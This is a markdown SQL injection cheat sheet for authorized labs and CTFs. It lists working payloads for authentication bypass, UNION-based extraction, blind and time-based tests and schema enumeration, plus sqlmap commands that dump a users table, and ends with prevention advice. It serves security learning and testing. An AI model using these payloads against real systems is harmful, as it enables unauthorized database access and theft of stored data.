# SQL Injection (SQLi) Cheat Sheet

A practical reference for identifying, testing, and understanding SQL Injection vulnerabilities.

> **Scope:** Use these techniques only in authorized environments, such as HTB, PortSwigger Web Security Academy, CTFs, or systems you are explicitly allowed to test.

## 1. Entry Point Detection

Start by identifying parameters that may be incorporated into SQL queries.

Common injection points:

- URL parameters: `?id=1`
- Search fields
- Login forms
- HTTP headers
- Cookies
- POST request parameters
- JSON and XML parameters

### Basic test characters

```sql
'
"
`
')
")
'))
"))
```

Look for:
- SQL error messages.
- Unexpected changes in the response.
- HTTP status code differences.
- Missing or additional results.
- Different response times.

## 2. Authentication Bypass

Authentication bypass attempts to alter the logic of a login query.

Example vulnerable query:

```sql
SELECT * FROM users
WHERE username = 'INPUT'
AND password = 'INPUT';
```

### Common payloads

```sql
' OR '1'='1'--
' OR 1=1-- -
admin'--
admin' #
' OR 1=1#
```

Parentheses may change the required syntax:

```sql
') OR ('1'='1'--
') OR 1=1-- -
```

**Important:**
- The comment syntax depends on the DBMS.
- The number of quotes and parentheses depends on the original query.
- Authentication bypass is not guaranteed by a payload. It depends on how the application constructs its SQL query.

## 3. SQL Comments

Comments can be used to ignore the remaining part of an original SQL statement.

| Syntax | DBMS |
|---|---|
| `-- ` | MySQL, PostgreSQL, MSSQL, SQLite |
| `#` | MySQL |
| `/* comment */` | MySQL, PostgreSQL, MSSQL, SQLite |

Examples:

```sql
'--
'-- -
'#
'/*
```

**Note:** MySQL requires whitespace or a control character after `--`.

## 4. Boolean-Based Testing

Boolean-based SQLi relies on comparing the application's response when an injected condition evaluates to TRUE or FALSE.

### Basic tests

```sql
' AND 1=1-- -
' AND 1=2-- -

1 AND 1=1
1 AND 1=2
```

Interpretation:

- TRUE condition: application may return its normal response.
- FALSE condition: application may return different content or no results.

### String comparisons

```sql
' AND 'a'='a'-- -
' AND 'a'='b'-- -
```

## 5. UNION-Based SQL Injection

The `UNION` operator combines results from multiple SELECT statements.

### Step 1: Determine the number of columns

Use `ORDER BY`:

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -
' ORDER BY 4-- -
```

Increase the column number until the query produces an error.

Alternatively, test with `UNION SELECT`:

```sql
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- -
```

The number of columns must match the original query.

### Step 2: Identify visible columns

```sql
' UNION SELECT 'a',NULL,NULL-- -
' UNION SELECT NULL,'a',NULL-- -
' UNION SELECT NULL,NULL,'a'-- -
```

### Step 3: Retrieve information

Once the column count and visible positions are known, database-specific queries can be used to retrieve information.

Example:

```sql
' UNION SELECT NULL,version(),NULL-- -
```

The function and syntax depend on the DBMS.

## 6. Database Enumeration

### MySQL

```sql
SELECT VERSION();
SELECT DATABASE();
SELECT USER();

SELECT schema_name
FROM information_schema.schemata;

SELECT table_name
FROM information_schema.tables
WHERE table_schema = DATABASE();

SELECT column_name
FROM information_schema.columns
WHERE table_name = 'users';
```

### PostgreSQL

```sql
SELECT version();
SELECT current_database();
SELECT current_user;

SELECT schema_name
FROM information_schema.schemata;

SELECT table_name
FROM information_schema.tables
WHERE table_schema = 'public';

SELECT column_name
FROM information_schema.columns
WHERE table_name = 'users';
```

### Microsoft SQL Server

```sql
SELECT @@VERSION;
SELECT DB_NAME();
SELECT SYSTEM_USER;

SELECT name FROM sys.databases;

SELECT name
FROM sys.tables;

SELECT name
FROM sys.columns
WHERE object_id = OBJECT_ID('users');
```

### SQLite

```sql
SELECT sqlite_version();

SELECT name
FROM sqlite_master
WHERE type = 'table';

PRAGMA table_info(users);
```

## 7. Error-Based SQL Injection

Error-based SQLi uses database errors to infer information.

Useful indicators:

- Syntax errors.
- Type conversion errors.
- Invalid function arguments.
- Database-specific error messages.

Example PostgreSQL expression:

```sql
SELECT CAST('not-a-number' AS INTEGER);
```

This generates a type conversion error.

Example MSSQL expression:

```sql
SELECT CONVERT(INT, 'not-a-number');
```

**Remember:** Error messages can reveal the DBMS, query structure, and sometimes information contained in the database.

## 8. Blind SQL Injection

Blind SQLi is used when query results are not directly displayed.

### Boolean-Based

The application behaves differently depending on whether a condition is true or false.

```sql
' AND 1=1-- -
' AND 1=2-- -
```

### Time-Based

The database introduces a delay when a condition is met.

| DBMS | Function |
|---|---|
| MySQL | `SLEEP(5)` |
| PostgreSQL | `pg_sleep(5)` |
| MSSQL | `WAITFOR DELAY '00:00:05'` |
| SQLite | No built-in equivalent to these delay functions |

Examples:

```sql
' AND SLEEP(5)-- -
```

```sql
'; SELECT pg_sleep(5)-- 
```

```sql
'; WAITFOR DELAY '00:00:05'-- 
```

A delayed response may indicate that the injected expression was executed, but network latency and application behavior must also be considered.

## 9. Stacked Queries

Stacked queries allow multiple SQL statements to be executed in sequence when the database driver and application permit it.

Example:

```sql
SELECT * FROM users WHERE id = 1;
SELECT version();
```

The semicolon separates statements.

**Important:** Support for stacked queries depends on the DBMS, driver, and application configuration. A semicolon alone does not guarantee that another statement will execute.

## 10. DBMS Fingerprinting

Identifying the database engine helps select the correct syntax and functions.

| DBMS | Version query | Current database |
|---|---|---|
| MySQL | `SELECT VERSION();` | `SELECT DATABASE();` |
| PostgreSQL | `SELECT version();` | `SELECT current_database();` |
| MSSQL | `SELECT @@VERSION;` | `SELECT DB_NAME();` |
| SQLite | `SELECT sqlite_version();` | No equivalent current database function |

Other useful indicators include error messages, SQL functions, and metadata table structures.

## 11. SQL Injection with SQLmap

SQLmap automates SQL injection detection and exploitation.

### Basic commands

```bash
# Test a URL parameter
sqlmap -u "http://target.htb/item.php?id=1"

# Specify the parameter
sqlmap -u "http://target.htb/item.php?id=1" -p id

# Enumerate databases
sqlmap -u "http://target.htb/item.php?id=1" --dbs

# List tables in a database
sqlmap -u "http://target.htb/item.php?id=1" -D database_name --tables

# List columns in a table
sqlmap -u "http://target.htb/item.php?id=1" -D database_name -T users --columns

# Retrieve table contents
sqlmap -u "http://target.htb/item.php?id=1" -D database_name -T users --dump

# Identify the DBMS
sqlmap -u "http://target.htb/item.php?id=1" --fingerprint
```

### POST requests

```bash
sqlmap -u "http://target.htb/login.php" \
--data="username=test&password=test"
```

### Authenticated requests

```bash
sqlmap -u "http://target.htb/dashboard.php?id=1" \
--cookie="PHPSESSID=SESSION_VALUE"
```

### Useful options

| Option | Description |
|---|---|
| `-p` | Specify injectable parameter |
| `--dbs` | Enumerate databases |
| `--tables` | Enumerate tables |
| `--columns` | Enumerate columns |
| `--dump` | Retrieve table data |
| `--current-user` | Retrieve current DB user |
| `--current-db` | Retrieve current database |
| `--banner` | Retrieve DBMS banner |
| `--technique=BEUSTQ` | Select injection techniques |
| `-r request.txt` | Load an HTTP request from a file |
| `--batch` | Use default answers automatically |
| `--level` | Set test level |
| `--risk` | Set test risk |

## 12. Quick Reference

| Objective | Technique |
|---|---|
| Detect injection | `'` or `"` |
| Test a condition | `AND 1=1` / `AND 1=2` |
| Bypass authentication | Boolean logic and SQL comments |
| Determine column count | `ORDER BY` |
| Test UNION injection | `UNION SELECT NULL,...` |
| Identify DBMS | Version and database functions |
| Enumerate databases | Metadata tables and DBMS-specific queries |
| Detect blind SQLi | Boolean or time-based responses |
| Automate testing | SQLmap |

## 13. Prevention

- Use parameterized queries / prepared statements.
- Avoid constructing SQL queries through string concatenation.
- Validate input according to expected data types.
- Apply least-privilege permissions to database accounts.
- Avoid exposing detailed SQL errors to users.
- Use secure ORM practices.
- Do not rely on WAFs as the primary security control.

## References and Labs

- [PayloadsAllTheThings - SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [PortSwigger - SQL Injection](https://portswigger.net/web-security/sql-injection)
- [OWASP - SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [SQLmap Documentation](https://sqlmap.org/)
- [PortSwigger Web Security Academy - SQLi Labs](https://portswigger.net/web-security/all-labs#sql-injection)
